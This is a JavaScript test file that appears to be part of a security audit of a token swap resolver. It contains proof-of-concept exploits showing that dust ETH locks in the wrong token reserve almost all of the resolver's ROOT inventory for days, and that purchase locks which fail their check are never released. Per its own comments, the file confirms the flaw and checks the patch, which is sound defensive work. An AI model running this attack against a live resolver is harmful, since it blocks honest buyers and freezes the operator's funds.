// PoC 1 (High, availability). On a purchase the resolver marks a user's lock as "seen" (lockSeen)
// without comparing its TOKEN with the quote's. A lock of 5.1e9 wei of ETH (0.0000000051 ETH) for a
// quote of 5 100 USDC (5.1e9 USDC units) is "seen": the reservation leaves the untaken bucket
// (maxUntakenShare no longer bounds it) and the payer's open-quote count (maxOpenQuotesPerPayer), and
// a purchase whose check fails is never released (handleBuy has no release path, unlike handleSell).
// One attacker holding 24 000 ROOT worth of USDC once (proof of funds reads a balance, it locks
// nothing) freezes 96 % of the resolver's ROOT for as long as its dust locks stay open: up to the
// escrow's 7-day maximum, and longer, since nobody refunds a dust lock.
//
// Asserts the attack SUCCEEDS on r10 (it fails once patch 01 is applied).
import { test } from "node:test";
import assert from "node:assert/strict";
import { setupWith, mintUsdc, quoted, ticks, iceAddress, ROOT, USDC, NATIVE, nowS } from "./lib/env.mjs";

test("dust locks in another token freeze the resolver's ROOT inventory for days", async () => {
  const env = await setupWith();
  try {
    const attackerEvm = env.evm.accounts[2];
    const attackerIdx = 2;
    const usdc = env.evm.usdc.address;
    const per = 24_000n * ROOT;
    const tokenAmount = (per * 255000n) / ROOT; // 6 120 USDC in units
    await mintUsdc(env, attackerEvm, tokenAmount); // held once, reused for every request
    const takes = [];
    for (let i = 0; i < 4; i++) {
      const userIce = await iceAddress(`a${i}`.padEnd(64, "1"));
      const r = await quoted(env, { side: "buy", rootAmount: per, userIce, userEvm: attackerEvm, token: usdc });
      assert.ok(r.quote, `request ${i} is quoted`);
      assert.equal(BigInt(r.quote.tokenAmount), tokenAmount);
      // The "first lock": ETH, the quote's token amount read as wei. Seven days, the escrow maximum.
      const expiry = (await env.evm.now()) + 7 * 24 * 3600 - 600;
      const lockId = await env.evm.userLock(attackerIdx, { token: NATIVE, recipient: env.resolverEvm, amount: tokenAmount, hashLock: r.hashLock, expiry });
      await env.take(r.boardSecret, r.request, r.quote, lockId.slice(2));
      await ticks(env, 2);
      const e = env.resolver.state[r.request.id];
      assert.equal(e.lockSeen, true, "the dust ETH lock counts as the purchase's lock");
      takes.push(r);
    }
    // An honest buyer of 5 000 ROOT gets nothing: the ROOT is reserved.
    const honestEvm = env.evm.accounts[5];
    await mintUsdc(env, honestEvm, 10_000n * USDC);
    const honest = await quoted(env, { side: "buy", rootAmount: 5_000n * ROOT, userIce: await iceAddress("b0".padEnd(64, "2")), userEvm: honestEvm, token: usdc }, 3000);
    assert.equal(honest.quote, null, "an honest purchase is refused");

    // Three days later, still frozen: nothing ever releases a purchase whose check fails.
    for (let d = 0; d < 3; d++) {
      await env.advance(24 * 3600);
      env.ice.mine(10_800);
      await ticks(env, 2);
    }
    for (const r of takes) {
      const e = env.resolver.state[r.request.id];
      assert.ok(e && !e.done && !e.released && !e.myLock, "reservation still held after 3 days");
    }
    const honest2 = await quoted(env, { side: "buy", rootAmount: 5_000n * ROOT, userIce: await iceAddress("b1".padEnd(64, "3")), userEvm: honestEvm, token: usdc }, 3000);
    assert.equal(honest2.quote, null, "still refused 3 days later");
    const spentWei = 4n * tokenAmount;
    console.log(`attack: 4 dust locks of ${tokenAmount} wei (${Number(spentWei) / 1e18} ETH in all, refundable) froze ${4n * per / ROOT} ROOT of ~99 950`);
  } finally {
    await env.close();
  }
});

// The same release gap with the right token: a purchase lock that can never pass the check (here
// it expires too soon) is held for as long as it stays open, even after its own expiry, because
// handleBuy has no release path. (On a sale the same case is released after lockSeenGraceSeconds.)
test("a purchase lock that can never pass is never released", async () => {
  const env = await setupWith();
  try {
    const userEvm = env.evm.accounts[3];
    const usdc = env.evm.usdc.address;
    const per = 10_000n * ROOT;
    const tokenAmount = (per * 255000n) / ROOT;
    await mintUsdc(env, userEvm, tokenAmount);
    const r = await quoted(env, { side: "buy", rootAmount: per, userIce: await iceAddress("c0".padEnd(64, "4")), userEvm, token: usdc });
    assert.ok(r.quote);
    await env.evm.usdc.as(3).write("approve", [env.evm.escrow.address, tokenAmount]);
    const expiry = (await env.evm.now()) + 3600; // 1 h: far less than the 10.5 h the resolver needs
    const lockId = await env.evm.userLock(3, { token: usdc, recipient: env.resolverEvm, amount: tokenAmount, hashLock: r.hashLock, expiry });
    await env.take(r.boardSecret, r.request, r.quote, lockId.slice(2));
    await ticks(env, 2);
    for (let d = 0; d < 2; d++) {
      await env.advance(24 * 3600);
      await ticks(env, 2);
    }
    const e = env.resolver.state[r.request.id];
    assert.ok(e && !e.done && !e.released && !e.myLock && e.commit?.root, "still reserved two days later, the lock long expired");
  } finally {
    await env.close();
  }
});
